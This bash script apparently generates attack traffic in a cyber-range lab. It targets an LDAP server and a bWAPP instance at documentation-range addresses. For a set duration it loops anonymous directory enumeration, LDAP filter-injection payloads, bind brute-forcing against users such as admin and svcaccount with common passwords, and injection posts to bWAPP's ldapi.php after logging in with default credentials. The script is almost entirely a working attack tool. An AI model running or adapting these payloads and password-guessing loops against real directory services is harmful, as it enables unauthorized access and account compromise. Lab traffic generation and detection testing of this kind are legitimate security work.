#!/usr/bin/env bash
TARGET="${1:-192.0.2.142}"
DURATION="${2:-120}"
END_TIME=$(( $(date +%s) + DURATION ))
PORT=8085
BASE_DN="dc=cyberrange,dc=local"
BWAPP_TARGET="192.0.2.141"
BWAPP_PORT=8082
echo "[LDAP] LDAP enumeration/injection → $TARGET (${DURATION}s)"
BWAPP_JAR="/tmp/bwapp_ldap_$$.txt"
curl -s -c "$BWAPP_JAR" -X POST "http://$BWAPP_TARGET:$BWAPP_PORT/login.php" -d "login=bee&password=bug&security_level=0&form=submit" -o /dev/null 2>/dev/null || true
INJECT=("*)(uid=*))(|(uid=*" "*" "admin)(|(password=*)" "*)")
ITER=0
while (( $(date +%s) < END_TIME )); do
    ldapsearch -x -H "ldap://$TARGET:$PORT" -b "$BASE_DN" "(objectClass=*)" uid cn mail 2>/dev/null | head -20 || true
    for p in "${INJECT[@]}"; do
        (( $(date +%s) >= END_TIME )) && break 2
        ldapsearch -x -H "ldap://$TARGET:$PORT" -b "ou=users,$BASE_DN" "(&(uid=$p)(objectClass=inetOrgPerson))" uid cn 2>/dev/null | head -5 || true
    done
    for user in alice bob admin svcaccount; do
        for pass in password admin123 "REDACTED_PASSWORD" Welcome1; do
            (( $(date +%s) >= END_TIME )) && break 3
            ldapsearch -x -H "ldap://$TARGET:$PORT" -D "uid=$user,ou=users,$BASE_DN" -w "$pass" -b "$BASE_DN" 2>/dev/null | head -1 || true
        done
    done
    for payload in "${INJECT[@]}"; do
        (( $(date +%s) >= END_TIME )) && break 2
        curl -sf -b "$BWAPP_JAR" -b "security_level=0" -X POST "http://$BWAPP_TARGET:$BWAPP_PORT/ldapi.php" -d "login=$payload&password=anything&form=submit" -o /dev/null 2>/dev/null || true
    done
    ITER=$(( ITER + 1 )); sleep 2
done
rm -f "$BWAPP_JAR"
echo "[LDAP] Done — $ITER iterations"
